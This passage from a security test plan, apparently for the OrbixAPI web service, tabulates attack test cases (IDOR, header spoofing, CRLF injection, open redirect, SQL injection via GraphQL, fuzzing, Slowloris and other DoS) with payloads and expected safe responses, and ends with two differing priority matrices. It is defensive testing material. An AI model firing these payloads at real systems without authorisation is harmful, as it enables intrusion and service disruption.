| N10 | Concurrent session invalidation | Login session A, login session B, logout A — does B still work? | Session | Depends on policy; should be logged out |
| N11 | Brute-force API key | Random orbx_ prefixed strings in Authorization | Proxy | 401, rate limited after threshold |
| N12 | Timing attack on API key comparison | Measure response time for valid prefix vs. random | Proxy | Constant-time comparison (no timing oracle) |
| N13 | Admin escalation via role tampering | Modify session data to add admin role | Session cookie | Role not accepted from client-supplied data |
| N14 | Account takeover via password reset race | Trigger reset twice, use both tokens simultaneously | Reset token | Only one token valid at a time |
| N15 | Login with unverified email | Account exists but email not verified | Login | 400 or 403, appropriate message |

---

## 15. Insecure Direct Object Reference (IDOR)

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| O01 | Access other user's connection | `GET /connections/999/edit` (belongs to another user) | URL | 403 or 404 |
| O02 | Edit other user's connection | `POST /connections/999/edit` | URL | 403 or 404 |
| O03 | Delete other user's connection | `POST /connections/999/delete` | URL | 403 or 404 |
| O04 | Access other user's API | `GET /generator/999/openapi.json` | URL | 403 or 404 |
| O05 | Toggle other user's API | `POST /generator/999/toggle` | URL | 403 or 404 |
| O06 | Delete other user's API | `POST /generator/999/delete` | URL | 403 or 404 |
| O07 | Revoke other user's API key | `POST /api-keys/999/revoke` | URL | 403 or 404 |
| O08 | Call API with another user's key | API belongs to user A, key belongs to user B | Proxy Authorization | 401 |
| O09 | Sequential ID enumeration | Try connection IDs 1, 2, 3 … 1000 | URL | Only own resources accessible |
| O10 | Negative ID | `GET /connections/-1/edit` | URL | 404 or 422 |
| O11 | Float ID | `GET /connections/1.5/edit` | URL | 422 |
| O12 | String ID | `GET /connections/abc/edit` | URL | 422 |
| O13 | Very large ID | `GET /connections/9999999999/edit` | URL | 404 |

---

## 16. HTTP & Protocol Attacks

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| P01 | HTTP method override (header) | `X-HTTP-Method-Override: DELETE` on GET | Any endpoint | Original GET processed, not DELETE |
| P02 | HTTP method override (param) | `?_method=DELETE` on GET | Any endpoint | Original GET processed |
| P03 | Host header injection | `Host: evil.com` | Any request | Password-reset URLs not generated for evil.com |
| P04 | Host header port injection | `Host: orbixapi.up.railway.app:8080` | Any request | Handled safely |
| P05 | X-Forwarded-For spoofing | `X-Forwarded-For: 127.0.0.1` | Any request | Not used for auth bypass |
| P06 | X-Forwarded-Host spoofing | `X-Forwarded-Host: evil.com` | Any request | No redirect to evil.com |
| P07 | X-Real-IP spoofing | `X-Real-IP: 127.0.0.1` | Any request | Not used for rate-limit bypass |
| P08 | Content-Type confusion | Send JSON body with `Content-Type: text/plain` | POST endpoints | 422 or 400 |
| P09 | HTTP request smuggling (TE.CL) | `Transfer-Encoding: chunked` + `Content-Length` mismatch | Any POST | Handled by Railway proxy safely |
| P10 | Oversized Cookie header | Cookie: A×8000 chars | Any request | 400 or 431 |
| P11 | Oversized Authorization header | Bearer + 10,000 random chars | Proxy | 401 or 400 |
| P12 | Missing Content-Type on POST | POST with body, no Content-Type | Form endpoints | 422 |
| P13 | CRLF injection in headers | `?redirect=https://evil.com%0d%0aSet-Cookie:x=1` | Any redirect param | CRLF stripped, no header injection |
| P14 | Open redirect | `?next=https://evil.com` | Any redirect param | Rejected or only relative paths allowed |
| P15 | Response splitting | Inject `\r\n` into any reflected header value | Any header echo | Stripped |
| P16 | Large number of headers | 1000 custom request headers | Any request | 400 or 431, no crash |

---

## 17. Input Fuzzing & Encoding

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| Q01 | Null byte injection | `value\x00` | Any text field | Null byte stripped or rejected |
| Q02 | Carriage return in field | `value\r\nX-Header: evil` | Any field | CR/LF stripped |
| Q03 | Unicode null | ` ` in JSON body | Any JSON field | Stripped or rejected |
| Q04 | RTL override character | `‮` (right-to-left override) | Any text field | Stored as-is (harmless server-side) |
| Q05 | Very long Unicode string | 10,000 CJK characters | Any text field | 400 or safely truncated |
| Q06 | Emoji in all fields | `🔥💀🎯` | Login, signup, connection name | 400 or stored correctly |
| Q07 | Homoglyph attack in email | `аdmin@orbixapi.com` (Cyrillic а) | Login email | Treated as different email, no bypass |
| Q08 | Zero-width characters | `admin​@orbixapi.com` | Login email | Not treated as `admin@orbixapi.com` |
| Q09 | JSON with duplicate keys | `{"email":"a","email":"b"}` | Any JSON endpoint | Last or first value used, no crash |
| Q10 | Deeply nested JSON | 1000-level nested object | Any JSON body | 400 or 422, no stack overflow |
| Q11 | JSON array as body | `[1,2,3]` instead of object | Any JSON endpoint | 422 |
| Q12 | JSON number overflow | `{"port": 99999999999999999999}` | Connection form | 422 or 400 |
| Q13 | Scientific notation in numeric param | `?limit=1e2` | Proxy limit | 400 or parsed as 100 |
| Q14 | Hex in numeric param | `?limit=0x10` | Proxy limit | 400 |
| Q15 | Boolean string in numeric param | `?limit=true` | Proxy limit | 400 |
| Q16 | Array param pollution | `?limit=10&limit=99` | Proxy | Last value used, no crash |
| Q17 | XML body to JSON endpoint | Send XML with `Content-Type: application/json` | Any JSON endpoint | 422 |
| Q18 | Billion laughs (XML bomb) | XML entity expansion in any XML-accepting field | N/A (app is JSON/form) | N/A — confirm no XML parsing paths exist |

---

## 18. Denial of Service (Application-Level)

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| R01 | Extremely long query string | URL with 8000-char query | Any GET | 414 or 400, no crash |
| R02 | Extremely long request body | 100 MB POST body | Any POST | 413, no crash |
| R03 | Slowloris — slow body send | Send POST headers, trickle body 1 byte/sec | Any POST | Server closes connection after timeout |
| R04 | ReDoS via filter value | Craft string causing catastrophic backtracking in regex | Filter value | Response within normal time (< 2s) |
| R05 | Mass filter params | `?col1=x&col2=x&…&col1000=x` (1000 filter params) | Proxy GET | 400 or 422, no crash or timeout |
| R06 | Deep pagination race | `?page=1000000&per_page=1000` (1 billion offset) | Proxy GET | 200 clamped or 400, query does not time out |
| R07 | Connection flood | 500 simultaneous unauthenticated GET / | Any | Rate limited or queued, no crash |
| R08 | Login flood | 200 rapid login attempts | POST /auth/login | 429 after 5/min, no crash |
| R09 | Signup flood | 100 rapid signup attempts | POST /auth/signup | 429 after 3/min, no crash |
| R10 | Large Parquet request | `?format=parquet&limit=1000` on million-row table | Proxy GET | Streams without OOM crash |
| R11 | Concurrent Parquet + JSON requests | 50 parallel requests mixing formats | Proxy | All complete, no deadlock |
| R12 | Infinite loop via recursive API path | `/api/v1/api/v1/api/v1/endpoint` | URL | 404 or 400 |

---

## 19. Information Disclosure

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| S01 | Stack trace in error response | Trigger 500 via malformed input | Any endpoint | Generic error message, no stack trace |
| S02 | DB error message exposure | Cause a DB-level error | Any endpoint | Generic error, no SQL state / driver info |
| S03 | Software version in headers | Any response | `Server` header | No FastAPI/Python/uvicorn version exposed |
| S04 | Connection creds in error | Bad connection test | `/connections/test-before-save` | Error message, no password reflected |
| S05 | Email enumeration on login | Login with unknown vs. known email | Login error message | Same error message for both |
| S06 | Email enumeration on password reset | Reset with unknown vs. known email | Forgot-password response | Same response for both |
| S07 | Timing-based email enumeration | Measure response time login unknown vs. known | Login | Response time similar (constant-time check) |
| S08 | API key prefix in list | GET /api-keys/ | Page HTML | Only key prefix shown, never raw key |
| S09 | Raw key in subsequent requests | Create key, reload /api-keys/ page | Page HTML | Raw key absent (shown once only) |
| S10 | DB connection string in source | Inspect any HTML page source | Any page | No DSN / host / password in HTML |
| S11 | Internal path in error messages | Trigger file-not-found | Any endpoint | No `/app/`, `/home/`, `/usr/` paths revealed |
| S12 | Swagger/OpenAPI exposes internals | GET /swagger or /openapi.json | URL | 404 in production |
| S13 | Debug mode off in production | Any response | `X-Debug` header / verbose errors | No debug info in responses |
| S14 | Environment variables in response | Probe any endpoint | Any | No `SECRET_KEY`, `DB_PASSWORD`, etc. in responses |

---

## 20. GraphQL Proxy

| # | Test Case | Payload | Where | Expected Result |
|---|-----------|---------|-------|-----------------|
| T01 | Introspection query | `{ __schema { types { name } } }` | POST /graphql/{path} | 200 or 403 depending on policy |
| T02 | Nested query depth bomb | 100-level nested selection set | POST /graphql/{path} | 400 or depth-limited |
| T03 | Alias-based field duplication | 1000 aliases for same field | POST /graphql/{path} | 400 or limited |
| T04 | Unauthenticated GraphQL access | No API key | POST /graphql/{path} | 401 |
| T05 | SQL injection via GraphQL arg | `{ users(name: "' OR 1=1 --") { id } }` | POST /graphql/{path} | Parameterised, no injection |
| T06 | GraphQL mutation on read-only API | Send mutation | POST /graphql/{path} | 403 |
| T07 | Malformed GraphQL body | `{bad query` | POST /graphql/{path} | 400, parse error |

---

## Priority Matrix

| Priority | IDs | Reason |
|----------|-----|--------|
| P0 — Must pass | A01–A04, A07, A13, A23, E01–E04, E63–E65, F01–F08, F11–F12, K01–K15, L01–L09, M01–M10, N07–N09, O01–O09 | Core auth, all injection types, SSRF, session, IDOR |
| P1 — Should pass | A14–A22, B03–B10, E11–E41, E71–E74, F09–F10, F13–F21, K16–K34, L10–L16, M11–M18, N01–N06, N10–N15, P01–P16 | Blind injection, XSS variants, JWT attacks, HTTP attacks |
| P2 — Nice to pass | B19–B30, C01–C21, D01–D18, E42–E70, G01–G05, Q01–Q18, R01–R12, S01–S14 | Fuzzing, DoS, info disclosure, full write-path |
| P3 — Informational | H01–H02, I01–I05, J01–J15, T01–T07 | Infrastructure, billing, GraphQL |

| Priority | IDs | Reason |
|----------|-----|--------|
| P0 — Must pass | A01–A04, A07, A13, A23, E01–E04, E63–E65, F01–F08, F11–F12 | Core auth, injection, CSRF, auth isolation |
| P1 — Should pass | A14–A22, B03–B10, E11–E41, E71–E74, F09–F10, F13–F21 | Boundary, rate limiting, security headers |
| P2 — Nice to pass | B19–B30, C01–C21, D01–D18, E42–E70, G01–G05 | CRUD, filtering, full write-path, analytics |
| P3 — Informational | H01–H02, I01–I05, J01–J15 | Infrastructure, billing, edge UI |
